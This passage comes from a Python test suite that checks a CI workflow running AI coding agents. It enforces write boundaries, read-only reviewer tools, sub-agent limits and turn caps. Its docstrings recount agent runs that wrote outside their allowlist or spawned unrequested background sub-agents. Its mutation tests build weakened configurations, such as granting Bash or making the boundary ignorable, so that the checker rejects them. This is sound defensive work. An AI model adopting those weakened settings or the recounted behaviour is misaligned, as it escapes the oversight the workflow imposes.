                    (agent_effort_literal, "`agent` runs at --effort IMPLEMENTER_EFFORT"),
                    (agent_model_literal, "the Claude step in `agent` runs its role's model"),
                    (pick_literal, "the pick probes the model the implementer step chose"),
                    (pick_route_env, "the pick probes the model the implementer step chose")))

    def test_report_names_the_model_the_implementer_ran(self):
        """An issue owing a RED run is built on the review model, and report
        says so rather than naming the dev model it did not run."""
        calls = Report.run_report(self, PR_URL="https://example.invalid/pr/1", EPIC="false", RUNTIME="claude",
                                  IMPLEMENTER_MODEL="claude-opus-5-5")
        self.assertIn("built on `claude-opus-5-5`", calls)
        self.assertNotIn("built on `claude-sonnet-5-5`", calls)
        # The allow case: an issue owing none names the dev model.
        calls = Report.run_report(self, PR_URL="https://example.invalid/pr/1", EPIC="false", RUNTIME="claude",
                                  IMPLEMENTER_MODEL="claude-sonnet-5-5")
        self.assertIn("built on `claude-sonnet-5-5`", calls)

    def test_report_naming_the_dev_model_for_every_issue_is_rejected(self):
        def dev_again(w):
            st = w["jobs"]["report"]["steps"][0]
            st["run"] = st["run"].replace("built on \\`$IMPLEMENTER_MODEL\\`", "built on \\`$DEV_MODEL\\`", 1)

        def unread(w):
            del w["jobs"]["report"]["steps"][0]["env"]["IMPLEMENTER_MODEL"]

        self.cases(((dev_again, "report names the model the single-issue implementer ran"),
                    (unread, "report names the model the single-issue implementer ran")))


# A boundary standing in for .github/agent-write-boundary's frozen seam
# (`<allowlist> [--problem <file>]`, one `problem=…` line appended on a
# refusal): it logs its argv and the paths it was handed, and refuses any path
# outside src/. The step's wiring is what is under test, not the boundary.
FAKE_BOUNDARY = r"""#!/bin/bash
printf '%s\n' "$@" > "$BOUNDARY_LOG.argv"
tr '\0' '\n' > "$BOUNDARY_LOG.paths"
bad=$(grep -v '^src/' "$BOUNDARY_LOG.paths" | head -n 1)
if [ -n "$bad" ]; then
    if [ "$2" = "--problem" ]; then
        echo "problem=the patch writes outside .github/agent-allowed-paths: \`$bad\`" >> "$3"
    fi
    exit 1
fi
exit 0
"""
NEW_FILE_PATCH = ("diff --git a/{0} b/{0}\nnew file mode 100644\n--- /dev/null\n+++ b/{0}\n"
                  "@@ -0,0 +1 @@\n+print('x')\n")


class EarlyBoundary(GitFixtures, Checker):
    """The Claude implementers hold their candidate to the default branch's
    write boundary, set aside before the model, before any review spends on
    it; publish's refusal names its paths. A downstream-project run
    wrote a path outside its allowlist and was refused only by publish, five
    review jobs later, and report said only "a branch may exist"."""

    def run_boundary(self, run, tmp, patch_path, guards_dir, base_var):
        env = self.git_fixture(tmp)
        t = Path(tmp)
        base = subprocess.run(["git", "rev-parse", "HEAD"], cwd=tmp, env=env, check=True,
                              capture_output=True, text=True).stdout.strip()
        guards = t / "rt" / guards_dir
        guards.mkdir(parents=True)
        (guards / "agent-write-boundary").write_text(FAKE_BOUNDARY)
        (guards / "agent-allowed-paths").write_text("src/\n")
        (t / ".agent").mkdir()
        (t / ".agent/agent.patch").write_text(NEW_FILE_PATCH.format(patch_path))
        env.update({"RUNNER_TEMP": str(t / "rt"), base_var: base, "BOUNDARY_LOG": str(t / "rt/log")})
        result = run_bash(run, tmp, env)
        self.github_output = env["GITHUB_OUTPUT"]
        return result, Path(env["GITHUB_OUTPUT"]).read_text(), t / "rt/log"

    def test_the_implementers_boundary_refuses_before_any_review(self):
        for job in ("agent", "agent-epic"):
            with self.subTest(job=job), tempfile.TemporaryDirectory() as tmp:
                result, output, log = self.run_boundary(step(BASE, job, "boundary")["run"], tmp,
                                                        "back-end/cmd/api/main.go", "boundary", "BASE")
                self.assertNotEqual(result.returncode, 0)
                self.assertEqual(output, "problem=the patch writes outside .github/agent-allowed-paths: "
                                         "`back-end/cmd/api/main.go`\n")
                self.assertEqual(Path(str(log) + ".argv").read_text().splitlines(),
                                 [str(Path(tmp) / "rt/boundary/agent-allowed-paths"), "--problem",
                                  self.github_output])
                self.assertEqual(Path(str(log) + ".paths").read_text(), "back-end/cmd/api/main.go\n")
                self.assertIn("steps.boundary.outputs.problem", BASE["jobs"][job]["outputs"]["collect_problem"])
            # The allow case: a path inside the allowlist passes, naming nothing.
            with self.subTest(job=job, path="allowed"), tempfile.TemporaryDirectory() as tmp:
                result, output, _ = self.run_boundary(step(BASE, job, "boundary")["run"], tmp,
                                                      "src/ok.py", "boundary", "BASE")
                self.assertEqual(result.returncode, 0, result.stderr)
                self.assertEqual(output, "")

    def test_the_boundary_s_problem_reaches_the_issue(self):
        line = "the patch writes outside .github/agent-allowed-paths: `back-end/cmd/api/main.go`"
        calls = Report.run_report(self, COLLECT_PROBLEM=line)
        self.assertIn("Not implemented: " + line + ". The model had already run", calls)
        self.assertNotIn("a branch may exist", calls)

    def test_a_publish_refusal_reaches_the_issue_with_its_reason(self):
        line = "the patch writes outside .github/agent-allowed-paths: `back-end/cmd/api/main.go`"
        self.assertIn("steps.verify.outputs.problem", BASE["jobs"]["publish"]["outputs"]["problem"])
        with tempfile.TemporaryDirectory() as tmp:
            result, output, _ = self.run_boundary(step(BASE, "publish", "verify")["run"], tmp,
                                                  "back-end/cmd/api/main.go", "guards", "PARENT")
            self.assertNotEqual(result.returncode, 0)
            self.assertEqual(output, "problem=" + line + "\n")
        with tempfile.TemporaryDirectory() as tmp:
            result, output, _ = self.run_boundary(step(BASE, "publish", "verify")["run"], tmp,
                                                  "src/ok.py", "guards", "PARENT")
            self.assertEqual(result.returncode, 0, result.stderr)
            self.assertEqual(output, "")
        calls = Report.run_report(self, PUBLISH_PROBLEM=line)
        self.assertIn("Not implemented: " + line + ".", calls)
        self.assertNotIn("a branch may exist", calls)

    def test_a_candidate_that_does_not_apply_is_named_at_publish(self):
        with tempfile.TemporaryDirectory() as tmp:
            env = self.git_fixture(tmp)
            t = Path(tmp)
            (t / ".agent").mkdir()
            (t / ".agent/agent.patch").write_text("diff --git a/x b/x\n--- a/x\n+++ b/x\n@@ -1 +1 @@\n-a\n+b\n")
            env.update({"RUNNER_TEMP": str(t / "rt"), "PARENT": "HEAD"})
            (t / "rt").mkdir()
            result = run_bash(step(BASE, "publish", "verify")["run"], tmp, env)
            self.assertNotEqual(result.returncode, 0)
            self.assertEqual(Path(env["GITHUB_OUTPUT"]).read_text(),
                             "problem=the final candidate does not apply in a throwaway index; nothing is published\n")

    def test_the_early_boundary_moved_weakened_or_dropped_is_rejected(self):
        def no_aside(w, job):
            st = step(w, job, "aside")
            st["run"] = 'cp .github/agent-diagnose "$RUNNER_TEMP/agent-diagnose"\n'

        def no_names_file(w, job):
            st = step(w, job, "aside")
            st["run"] = st["run"].replace(" .github/agent-denied-names", "", 1)

        def from_the_checkout(w, job):
            st = step(w, job, "boundary")
            st["run"] = st["run"].replace('"$RUNNER_TEMP/boundary/agent-write-boundary"',
                                          ".github/agent-write-boundary", 1)

        def no_problem(w, job):
            st = step(w, job, "boundary")
            st["run"] = st["run"].replace(' --problem "$GITHUB_OUTPUT"', "", 1)

        def ignorable(w, job):
            step(w, job, "boundary")["continue-on-error"] = True

        def conditional(w, job):
            step(w, job, "boundary")["if"] = "steps.finished.outputs.finished == 'true'"

        def after_upload(w, job):
            js = w["jobs"][job]["steps"]
            b = step(w, job, "boundary")
            js.remove(b)
            js.insert(next(i for i, s in enumerate(js) if (s.get("with") or {}).get("name") == "agent-patch") + 1, b)

        def dropped(w, job):
            js = w["jobs"][job]["steps"]
            js.remove(step(w, job, "boundary"))

        def unheard(w, job):
            w["jobs"][job]["outputs"]["collect_problem"] = "${{ steps.collect.outputs.problem }}"

        def other_base(w, job):
            step(w, job, "boundary")["env"]["BASE"] = "${{ github.event.repository.default_branch }}"

        cases = ((no_aside, "sets the diagnostics script aside straight after the checkout, and the default"),
                 (no_names_file, "sets the diagnostics script aside straight after the checkout, and the default"),
                 (from_the_checkout, "runs the set-aside write boundary on the candidate"),
                 (no_problem, "runs the set-aside write boundary on the candidate"),
                 (ignorable, "runs the set-aside write boundary on the candidate"),
                 (conditional, "runs the set-aside write boundary on the candidate"),
                 (after_upload, "uploads .agent/ once, straight after Collect and the early write boundary"),
                 (dropped, "uploads .agent/ once, straight after Collect and the early write boundary"),
                 (unheard, "exposes Collect's refusal as `collect_problem`"),
                 (other_base, "runs the set-aside write boundary on the candidate"))
        for job in ("agent", "agent-epic"):
            for mutate, expect in cases:
                with self.subTest(job=job, mutation=mutate.__name__):
                    workflow = copy.deepcopy(BASE)
                    mutate(workflow, job)
                    self.assertNotEqual(workflow, BASE, "the mutant changed nothing")
                    self.assert_fails_with(workflow, expect)

    def test_an_early_boundary_on_the_opencode_implementer_is_rejected(self):
        def copied(w):
            js = w["jobs"]["agent-opencode"]["steps"]
            js.insert(js.index(collect(w, "agent-opencode")) + 1, copy.deepcopy(step(BASE, "agent", "boundary")))

        self.cases(((copied, "`agent-opencode` runs no early boundary"),))

    def test_publish_s_boundary_unnamed_or_silent_is_rejected(self):
        def no_problem(w):
            st = step(w, "publish", "verify")
            st["run"] = st["run"].replace(' --problem "$GITHUB_OUTPUT"', "", 1)

        def unheard(w):
            w["jobs"]["publish"]["outputs"]["problem"] = w["jobs"]["publish"]["outputs"]["problem"].replace(
                "steps.verify.outputs.problem || ", "", 1)

        def apply_unnamed(w):
            st = step(w, "publish", "verify")
            st["run"] = st["run"].replace(
                'echo "problem=the final candidate does not apply in a throwaway index; nothing is published" '
                '>> "$GITHUB_OUTPUT"', 'echo "the final candidate does not apply" >&2', 1)

        def problem_elsewhere(w):
            st = step(w, "publish", "verify")
            st["run"] = st["run"].replace('--problem "$GITHUB_OUTPUT"', '--problem "$RUNNER_TEMP/problem"', 1)

        self.cases(((no_problem, "write job `publish` runs only the exact trusted guard invocation"),
                    (no_problem, "the guard invocation has no inert flags"),
                    (problem_elsewhere, "the guard invocation has no inert flags"),
                    (unheard, "publish's problem output carries"),
                    (apply_unnamed, "publish's boundary step is `verify`, and a patch that does not apply")))


class ReviewDelegation(Checker):
    """A review delegates to one read-only, foreground reader and nothing
    else, and one that did not finish fails visibly (a downstream-project review-c1
    handed a 19 679-line patch to eight general-purpose sub-agents in the
    background, ended in 144 s and wrote no envelope)."""

    run_mutants = ReviewLoop.run_mutants
    claude = staticmethod(ReviewLoop.claude)
    js = staticmethod(ReviewLoop.js)

    def test_a_review_delegating_outside_its_one_reader_is_rejected(self):
        def args(w, job, old, new):
            st = self.claude(w, job)
            self.assertIn(old, st["with"]["claude_args"])
            st["with"]["claude_args"] = st["with"]["claude_args"].replace(old, new, 1)

        def reader_writes(w, job):
            args(w, job, '"tools":["Read","Glob","Grep"]', '"tools":["Read","Glob","Grep","Write"]')

        def reader_bash(w, job):
            args(w, job, '"tools":["Read","Glob","Grep"]', '"tools":["Read","Glob","Grep","Bash"]')

        def reader_every_tool(w, job):
            args(w, job, ',"tools":["Read","Glob","Grep"]', "")

        def reader_missing(w, job):
            st = self.claude(w, job)
            st["with"]["claude_args"] = re.sub(r"--agents '[^']*'", "", st["with"]["claude_args"])

        def reader_on_the_dev_model(w, job):
            args(w, job, '"model":"${{ env.AGENT_REVIEW_MODEL }}"', '"model":"${{ env.AGENT_DEV_MODEL }}"')

        def reader_xhigh(w, job):
            args(w, job, '"effort":"high","model":"${{ env.AGENT_REVIEW_MODEL }}","maxTurns":150',
                 '"effort":"xhigh","model":"${{ env.AGENT_REVIEW_MODEL }}","maxTurns":150')

        def reader_unbounded(w, job):
            args(w, job, '"maxTurns":150', '"maxTurns":500')

        def reader_writes_by_prompt(w, job):
            args(w, job, "Write and change nothing: your reply is your report.",
                 "Write your findings to .agent-review/envelope.json.")

        def a_second_reader(w, job):
            args(w, job, "}}'", '},"patch-writer":{"description":"x","prompt":"x","effort":"xhigh",'
                                '"model":"${{ env.AGENT_REVIEW_MODEL }}","maxTurns":80,"tools":["Read"]}}\'')

        def general_purpose_allowed(w, job):
            args(w, job, "Agent(general-purpose),", "")

        def general_purpose_granted(w, job):
            args(w, job, "Agent(patch-reader)", "Agent(patch-reader),Agent(general-purpose)")

        def background_allowed(w, job):
            args(w, job, "Agent(run_in_background:true),", "")

        def model_param_allowed(w, job):
            args(w, job, "Agent(model:*),", "")

        def project_agent_allowed(w, job):
            args(w, job, ",Agent(oss-reviewer)", "")

        def bash_allowed(w, job):
            args(w, job, '--disallowedTools "Bash,', '--disallowedTools "')

        def reader_ungranted(w, job):
            args(w, job, ",Agent(patch-reader)", "")

        def env_dropped(var):
            def mutate(w, job):
                del self.claude(w, job)["env"][var]
            mutate.__name__ = "without " + var
            return mutate

        def env_widened(w, job):
            self.claude(w, job)["env"]["CLAUDE_CODE_SUBAGENT_MODEL"] = "claude-sonnet-5-5"

        def env_in_settings(w, job):
            st = self.claude(w, job)
            st["with"]["settings"] = json.dumps({"permissions": {"blockReadsOutsideWorkingDirectories": True},
                                                 "env": st.pop("env")})

        def delegation_dropped(w, job):
            st = self.claude(w, job)
            st["with"]["prompt"] = st["with"]["prompt"].replace("Wait for every report", "Do not wait for the reports")

        def threshold_moved(w, job):
            st = self.claude(w, job)
            st["with"]["prompt"] = st["with"]["prompt"].replace("over 3000 lines", "over 300 lines")

        def readers_uncapped(w, job):
            # The cap of six, put back to the part size that let one review
            # spawn eighteen readers.
            st = self.claude(w, job)
            self.assertIn("at most six parts of about equal size", " ".join(st["with"]["prompt"].split()))
            st["with"]["prompt"] = re.sub(r"at most six parts of about\s+equal size",
                                          "parts of at most 2500 lines", st["with"]["prompt"], count=1)

        self.run_mutants((
            (reader_writes, "patch-reader in `%(job)s` is given the file tools and nothing else"),
            (reader_bash, "patch-reader in `%(job)s` is given the file tools and nothing else"),
            (reader_every_tool, "patch-reader in `%(job)s` is given the file tools and nothing else"),
            (reader_missing, "the review in `%(job)s` defines exactly patch-reader"),
            (reader_missing, "the model step in `%(job)s` passes each of its flags"),
            (reader_on_the_dev_model, "patch-reader in `%(job)s` runs the review model"),
            (reader_xhigh, "patch-reader in `%(job)s` runs the review model at high, with at most"),
            (reader_unbounded, "patch-reader in `%(job)s` runs the review model at high, with at most"),
            (reader_writes_by_prompt, "patch-reader in `%(job)s` reports to the reviewer and writes nothing"),
            (a_second_reader, "the review in `%(job)s` defines one sub-agent"),
            (general_purpose_allowed, "the review in `%(job)s` denies Bash, every other agent type"),
            (general_purpose_granted, "the review in `%(job)s` is granted exactly Read, Glob, Grep and its one reader"),
            (background_allowed, "the review in `%(job)s` denies Bash, every other agent type"),
            (model_param_allowed, "the review in `%(job)s` denies Bash, every other agent type"),
            (project_agent_allowed, "the review in `%(job)s` denies Bash, every other agent type"),
            (bash_allowed, "the review in `%(job)s` denies Bash outright"),
            (reader_ungranted, "the review in `%(job)s` is granted exactly Read, Glob, Grep and its one reader"),
            (env_dropped("CLAUDE_CODE_DISABLE_BACKGROUND_TASKS"),
             "the model step in `%(job)s` sets exactly the three sub-agent variables"),
            (env_dropped("CLAUDE_CODE_MAX_SUBAGENT_SPAWN_DEPTH"),
             "the model step in `%(job)s` sets exactly the three sub-agent variables"),
            (env_dropped("CLAUDE_AGENT_SDK_DISABLE_BUILTIN_AGENTS"),
             "the model step in `%(job)s` sets exactly the three sub-agent variables"),
            (env_widened, "the model step in `%(job)s` sets exactly the three sub-agent variables"),
            (env_in_settings, "the model step in `%(job)s` sets exactly the three sub-agent variables"),
            (env_in_settings, "the model step's inline settings in `%(job)s` are exactly"),
            (delegation_dropped, "the prompt in `%(job)s` says when to hand parts to patch-readers"),
            (threshold_moved, "the prompt in `%(job)s` says when to hand parts to patch-readers"),
            (readers_uncapped, "the prompt in `%(job)s` says when to hand parts to patch-readers")),
            REVIEW_JOBS)

    def test_a_review_that_did_not_finish_reading_as_finished_is_rejected(self):
        def no_salvage(w, job):
            del self.claude(w, job)["continue-on-error"]

        def no_limit_of_its_own(w, job):
            del self.claude(w, job)["timeout-minutes"]

        def old_job_limit(w, job):
            w["jobs"][job]["timeout-minutes"] = 45

        def no_finished(w, job):
            js = self.js(w, job)
            js.remove(next(s for s in js if s.get("id") == "finished"))

        def finished_on_any_failure(w, job):
            s = next(s for s in self.js(w, job) if s.get("id") == "finished")
            s["run"] = s["run"].replace('[ "$STOP_REASON" = "success" ]', "true")

        def finished_before_diagnose(w, job):
            js = self.js(w, job)
            fin = next(s for s in js if s.get("id") == "finished")
            js.remove(fin)
            js.insert(js.index(next(s for s in js if s.get("id") == "diagnose")), fin)

        def stamped_unfinished(w, job):
            del next(s for s in self.js(w, job) if s.get("id") == "stamp")["if"]

        def uploaded_unfinished(w, job):
            up = next(s for s in self.js(w, job) if str((s.get("with") or {}).get("name", "")).startswith("review-opus-"))
            del up["if"]

        def no_refusal(w, job):
            js = self.js(w, job)
            js.remove(next(s for s in js if s.get("name") == "Fail a review that did not finish"))

        def soft_refusal(w, job):
            s = next(s for s in self.js(w, job) if s.get("name") == "Fail a review that did not finish")
            s["run"] = s["run"].replace("exit 1", "exit 0")

        def refusal_with_a_file(w, job):
            s = next(s for s in self.js(w, job) if s.get("name") == "Fail a review that did not finish")
            s["run"] += "\nbash .agent-review/run.sh"

        self.run_mutants((
            (no_salvage, "the model step in `%(job)s` carries continue-on-error"),
            (no_limit_of_its_own, "the model step in `%(job)s` carries continue-on-error and 100 minutes"),
            (old_job_limit, "the model step in `%(job)s` carries continue-on-error and 100 minutes"),
            (old_job_limit, "job `%(job)s` is bounded at 210"),
            (no_finished, "job `%(job)s` decides `finished` by the implementer's exact step"),
            (finished_on_any_failure, "job `%(job)s` decides `finished` by the implementer's exact step"),
            (finished_before_diagnose, "job `%(job)s` decides `finished` by the implementer's exact step"),
            (stamped_unfinished, "job `%(job)s` stamps and uploads its envelope only for a review that finished"),
            (stamped_unfinished, "job `%(job)s` stamps its envelope after the model"),
            (uploaded_unfinished, "job `%(job)s` stamps and uploads its envelope only for a review that finished"),
            (no_refusal, "job `%(job)s` fails explicitly, at its last step"),
            (soft_refusal, "job `%(job)s` fails explicitly, at its last step"),
            (refusal_with_a_file, "job `%(job)s` runs no project code")),
            REVIEW_JOBS)

    def test_a_review_s_refusal_fails_only_an_unfinished_review(self):
        for job in REVIEW_JOBS:
            last = BASE["jobs"][job]["steps"][-1]
            self.assertEqual(last["if"], "steps.finished.outputs.finished != 'true'")
            with self.subTest(job=job), tempfile.TemporaryDirectory() as tmp:
                result = run_bash(last["run"], tmp, {"PATH": os.defpath, "MODEL_OUTCOME": "failure",
                                                     "STOP_REASON": "error_max_turns"})
                self.assertNotEqual(result.returncode, 0)
                self.assertIn("result error_max_turns; no findings are stamped", result.stderr)
            # The allow case: a review that ended past --max-turns with its
            # own result `success` is finished, so it is stamped.
            fin = step(BASE, job, "finished")
            with self.subTest(job=job, outcome="failure past the cap"), tempfile.TemporaryDirectory() as tmp:
                out = Path(tmp) / "out"
                result = run_bash(fin["run"], tmp, {"PATH": os.defpath, "GITHUB_OUTPUT": str(out),
                                                    "MODEL_OUTCOME": "failure", "STOP_REASON": "success"})
                self.assertEqual(result.returncode, 0, result.stderr)
                self.assertEqual(out.read_text(), "finished=true\n")


class WriteBoundaryHandoff(Checker):
    """Every writer is told the write boundary before it writes (a downstream-project run
    wrote AGENTS.md and lost the implementer's twenty minutes learning it at
    publish), and the body names writes beyond the issue's `### Owns`."""

    def test_write_boundary_handoff_weakened_is_rejected(self):
        def unrendered(w):
            w["jobs"]["agent"]["steps"].remove(step(w, "agent", "write-boundary"))

        def after_the_model(w):
            js = w["jobs"]["agent-epic"]["steps"]
            wb = step(w, "agent-epic", "write-boundary")
            js.remove(wb)
            js.append(wb)

        def unpointed(w):
            st = step(w, "agent", "model")
            st["with"]["prompt"] = st["with"]["prompt"].replace(".agent/write-boundary.md", ".agent/issue-body.md")

        def opencode_unpointed(w):
            st = step(w, "agent-opencode", "prompt")
            st["env"]["PROMPT"] = st["env"]["PROMPT"].replace(".agent/write-boundary.md", ".agent/issue-body.md")
            st = step(w, "agent", "model")
            st["with"]["prompt"] = st["with"]["prompt"].replace(".agent/write-boundary.md", ".agent/issue-body.md")

        def from_the_checkout(w):
            st = step(w, "agent", "write-boundary")
            st["run"] = ("bash .github/agent-write-boundary --print .github/agent-allowed-paths "
                         "> .agent/write-boundary.md")

        def opencode_not_set_aside(w):
            st = step(w, "agent-opencode", "aside")
            st["run"] = 'cp .github/agent-diagnose "$RUNNER_TEMP/agent-diagnose"'

        def from_the_candidate(w):
            st = step(w, "agent-opencode", "write-boundary")
            st["run"] = st["run"].replace('--print "$RUNNER_TEMP/boundary/agent-allowed-paths"',
                                          "--print src/allowed")

        def referee_unrendered(w):
            st = step(w, "referee-c2", "prepare")
            st["run"] = "\n".join(ln for ln in st["run"].split("\n") if "write-boundary.md" not in ln)

        def referee_from_the_checkout(w):
            st = step(w, "referee-c1", "prepare")
            st["run"] = st["run"].replace('bash "$RUNNER_TEMP/trusted/tree/.github/agent-write-boundary"',
                                          "bash .github/agent-write-boundary")

        def resolver_unpointed(w):
            st = step(w, "conflict-resolve", "model")
            st["with"]["prompt"] = st["with"]["prompt"].replace(".agent-referee/write-boundary.md",
                                                                ".agent-referee/conflicts.txt")

        def unread_owns(w):
            del step(w, "body", "compose")["env"]["ISSUE_BODY"]

        self.cases(((unrendered, "job `agent` hands the model the write boundary"),
                    (after_the_model, "job `agent-epic` hands the model the write boundary"),
                    (unpointed, "job `agent` hands the model the write boundary"),
                    (opencode_unpointed, "job `agent-opencode` hands the model the write boundary"),
                    (from_the_candidate, "job `agent-opencode` hands the model the write boundary"),
                    (from_the_checkout, "job `agent` hands the model the write boundary"),
                    (opencode_not_set_aside, "job `agent-opencode` sets the diagnostics script aside"),
                    (referee_unrendered, "job `referee-c2` hands its model the write boundary"),
                    (referee_from_the_checkout, "job `referee-c1` hands its model the write boundary"),
                    (resolver_unpointed, "job `conflict-resolve` hands its model the write boundary"),
                    (unread_owns, "job `body` runs the tested script")))


class TurnCaps(Checker):
    """Every Claude cap went to 300 turns since features grew (a downstream-project
    referee-c1 ended at 151 turns of 150, its candidate unassembled), each
    model step's limit sized to reach it; the referees' shell returns to the
    root after each command (a downstream-project referee had 11 commands denied from the
    directory a `cd` left it in), and they run only the tests a fix touched,
    then the granted build and lint before finishing."""

    def test_turn_caps_and_their_time_and_tool_bounds_weakened_are_rejected(self):
        def implementer_old_cap(w):
            st = step(w, "agent", "model")
            st["with"]["claude_args"] = st["with"]["claude_args"].replace("--max-turns 300", "--max-turns 150")

        def builder_old_cap(w):
            st = step(w, "agent-epic", "model")
            st["with"]["claude_args"] = st["with"]["claude_args"].replace('"maxTurns":300', '"maxTurns":150', 1)

        def review_old_cap(w):
            st = step(w, "review-c2", "model")
            st["with"]["claude_args"] = st["with"]["claude_args"].replace("--max-turns 300", "--max-turns 150")

        def reader_old_cap(w):
            st = step(w, "referee-c1", "model")
            st["with"]["claude_args"] = st["with"]["claude_args"].replace('"maxTurns":150', '"maxTurns":80')

        def referee_old_limit(w):
            step(w, "referee-c1", "model")["timeout-minutes"] = 35

        def implementer_old_limit(w):
            step(w, "agent", "model")["timeout-minutes"] = 30

        def review_old_limit(w):
            step(w, "review-c3", "model")["timeout-minutes"] = 50

        def cwd_off_the_step(w):
            del step(w, "conflict-resolve", "model")["env"]["CLAUDE_BASH_MAINTAIN_PROJECT_WORKING_DIR"]

        def cwd_off_the_settings(w):
            st = step(w, "referee-c2", "model")
            settings = json.loads(st["with"]["settings"])
            del settings["env"]["CLAUDE_BASH_MAINTAIN_PROJECT_WORKING_DIR"]
            st["with"]["settings"] = json.dumps(settings)

        def whole_suites(w):
            st = step(w, "referee-c3", "model")
            st["with"]["prompt"] = st["with"]["prompt"].replace("While you fix, run only the tests", "Run the tests", 1)

        def no_build_before_finishing(w):
            st = step(w, "conflict-resolve", "model")
            st["with"]["prompt"] = st["with"]["prompt"].replace("each build command this lane grants you",
                                                                "each test command this lane grants you", 1)

        def whole_tree_lint(w):
            st = step(w, "referee-c1", "model")
            st["with"]["prompt"] = st["with"]["prompt"].replace(", and never a lint over the whole tree", "", 1)

        self.cases(((implementer_old_cap, "`--max-turns` in `agent` is 300"),
                    (builder_old_cap, "sub-agent `lot-builder` has exactly its keys and 300"),
                    (review_old_cap, "`--max-turns` in `review-c2` is 300"),
                    (reader_old_cap, "the referee in `referee-c1` defines exactly finding-reader"),
                    (referee_old_limit, "the model step in `referee-c1` has 70 minutes of its own"),
                    (referee_old_limit, "holds its --max-turns at 13 s a turn"),
                    (implementer_old_limit, "holds its --max-turns at 13 s a turn"),
                    (review_old_limit, "holds its --max-turns at 13 s a turn"),
                    (cwd_off_the_step, "the model step in `conflict-resolve` is `model`, on the implicit success(), "
                                       "handed the shell's return to the root"),
                    (cwd_off_the_settings, "the model step's inline settings in `referee-c2` are exactly the read "
                                           "fence, the three sub-agent variables and the shell's return to the root"),
                    (whole_suites, "the prompt in `referee-c3` runs only the tests a fix touched"),
                    (no_build_before_finishing, "the prompt in `conflict-resolve` runs only the tests a fix touched"),
                    (whole_tree_lint, "the prompt in `referee-c1` runs only the tests a fix touched")))


class SandboxSalvage(Checker):
    """The referees and the conflict resolution: a run the action failed past
    its turn cap although its own result is `success` keeps its candidate (a
    downstream-project run: referee-c1 finished in 104 turns of 100 and
    its work was lost), and no sub-agent may inherit their Bash grant."""

    run_mutants = ReviewLoop.run_mutants
    claude = staticmethod(ReviewLoop.claude)

    def test_a_referee_finished_past_its_turn_cap_keeps_its_candidate(self):
        for job in SANDBOX_JOBS:
            fin = step(BASE, job, "finished")
            for outcome, subtype, finished in (("failure", "success", "true"), ("success", "", "true"),
                                               ("failure", "error_max_turns", "false"),
                                               ("cancelled", "success", "false")):
                with self.subTest(job=job, outcome=outcome, subtype=subtype), tempfile.TemporaryDirectory() as tmp:
                    out = Path(tmp) / "out"
                    result = run_bash(fin["run"], tmp, {"PATH": os.defpath, "GITHUB_OUTPUT": str(out),
                                                        "MODEL_OUTCOME": outcome, "STOP_REASON": subtype})
                    self.assertEqual(result.returncode, 0, result.stderr)
                    self.assertEqual(out.read_text(), "finished=%s\n" % finished)
            last = BASE["jobs"][job]["steps"][-1]
            with self.subTest(job=job, step="fail"), tempfile.TemporaryDirectory() as tmp:
                result = run_bash(last["run"], tmp, {"PATH": os.defpath, "MODEL_OUTCOME": "failure",
                                                     "STOP_REASON": "error_max_turns"})
                self.assertNotEqual(result.returncode, 0)
                self.assertIn("result error_max_turns", result.stderr)

    def test_a_referee_without_the_salvage_is_rejected(self):
        def no_continue(w, job):
            del step(w, job, "model")["continue-on-error"]

        def old_cap(w, job):
            st = step(w, job, "model")
            st["with"]["claude_args"] = st["with"]["claude_args"].replace("--max-turns 300", "--max-turns 100")

        def no_finished(w, job):
            w["jobs"][job]["steps"] = [st for st in w["jobs"][job]["steps"] if st.get("id") != "finished"]

        def loose_finished(w, job):
            st = step(w, job, "finished")
            st["run"] = st["run"].replace('[ "$MODEL_OUTCOME" = "failure" ] && ', "")

        def ungated_assemble(w, job):
            del step(w, job, "assemble")["if"]

        def ungated_stamp(w, job):
            del step(w, job, "good")["if"]

        def ungated_upload(w, job):
            for st in w["jobs"][job]["steps"]:
                if str((st.get("with") or {}).get("name", "")).startswith("candidate-"):
                    st["if"] = "steps.good.outcome == 'success'"

        def ungated_refusal(w, job):
            del named(w, job, "Refuse an invalid candidate")["if"]

        def green_unfinished(w, job):
            w["jobs"][job]["steps"].pop()

        def soft_unfinished(w, job):
            st = w["jobs"][job]["steps"][-1]
            st["run"] = st["run"].replace("exit 1", "exit 0")

        self.run_mutants((
            (no_continue, "the model step in `%(job)s` is `model`, on the implicit success(), handed"),
            (old_cap, "`--max-turns` in `%(job)s` is 300"),
            (no_finished, "job `%(job)s` decides `finished` by the implementer's exact step"),
            (loose_finished, "job `%(job)s` decides `finished` by the implementer's exact step"),
            (ungated_assemble, "job `%(job)s` assembles, normalises, stamps and refuses only a run that finished"),
            (ungated_stamp, "job `%(job)s` assembles, normalises, stamps and refuses only a run that finished"),
            (ungated_upload, "uploads its candidate once, as"),
            (ungated_refusal, "job `%(job)s` assembles, normalises, stamps and refuses only a run that finished"),
            (green_unfinished, "job `%(job)s` fails explicitly when the run did not finish"),
            (soft_unfinished, "job `%(job)s` fails explicitly when the run did not finish")),
            SANDBOX_JOBS)
        # The ledger is a referee's alone: its gate moved is refused there.
        self.run_mutants(((lambda w, job: step(w, job, "ledger").pop("if"),
                           "job `%(job)s` assembles, normalises, stamps and refuses only a run that finished"),),
                         REFEREE_JOBS)

    def test_a_referee_able_to_spawn_a_sub_agent_is_rejected(self):
        def args(w, job, old, new):
            st = self.claude(w, job)
            self.assertIn(old, st["with"]["claude_args"])
            st["with"]["claude_args"] = st["with"]["claude_args"].replace(old, new, 1)

        def general_purpose_allowed(w, job):
            args(w, job, "Agent(general-purpose),", "")

        def background_allowed(w, job):
            args(w, job, "Agent(run_in_background:true),", "")

        def no_denials(w, job):
            st = self.claude(w, job)
            st["with"]["claude_args"] = re.sub(r'--disallowedTools "[^"]*"', "", st["with"]["claude_args"])

        def env_dropped(var):
            def mutate(w, job):
                st = self.claude(w, job)
                settings = json.loads(st["with"]["settings"])
                del settings["env"][var]
                st["with"]["settings"] = json.dumps(settings)
            mutate.__name__ = "without " + var
            return mutate

        def env_on_the_step(w, job):
            st = self.claude(w, job)
            settings = json.loads(st["with"]["settings"])
            st["env"] = settings.pop("env")
            st["with"]["settings"] = json.dumps(settings)

        self.run_mutants((
            (general_purpose_allowed, "`%(job)s`'s --disallowedTools refuse every agent type"),
            (background_allowed, "`%(job)s`'s --disallowedTools refuse every agent type"),
            (no_denials, "`%(job)s`'s --disallowedTools refuse every agent type"),
            (no_denials, "the model step in `%(job)s` passes each of its flags"),
            (env_dropped("CLAUDE_CODE_DISABLE_BACKGROUND_TASKS"),
             "the model step's inline settings in `%(job)s` are exactly the read fence, the three sub-agent"),
